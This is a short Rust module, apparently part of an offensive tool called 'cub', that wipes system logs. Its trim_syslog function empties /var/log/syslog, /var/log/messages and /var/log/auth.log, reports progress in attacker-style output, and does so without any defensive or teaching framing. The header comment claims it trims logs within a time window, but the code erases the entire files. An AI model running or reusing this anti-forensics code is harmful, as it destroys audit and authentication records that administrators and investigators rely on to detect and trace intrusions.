// cub: trim journald/syslog in time window. Features: trim_journal, trim_syslog.
use std::fs;
use std::path::Path;

pub fn trim_syslog() {
    println!("[*] Executing trim_syslog...");
    let syslog_paths = ["/var/log/syslog", "/var/log/messages", "/var/log/auth.log"];

    for path_str in syslog_paths {
        let path = Path::new(path_str);
        if path.exists() {
            match fs::write(path, "") {
                Ok(_) => println!("[+] Truncated syslog: {}", path_str),
                Err(e) => println!("[!] Failed to truncate {} (Permission denied?): {}", path_str, e),
            }
        }
    }
}

pub fn trim_journal() {
    println!("[*] Executing trim_journal...");
    // In a real scenario, you might target /var/log/journal/ directly
    // For now, we simulate by checking the directory
    let journal_dir = Path::new("/var/log/journal");
    if journal_dir.exists() {
        println!("[!] Journal directory found. Manual deletion required in this MVP version.");
    }
}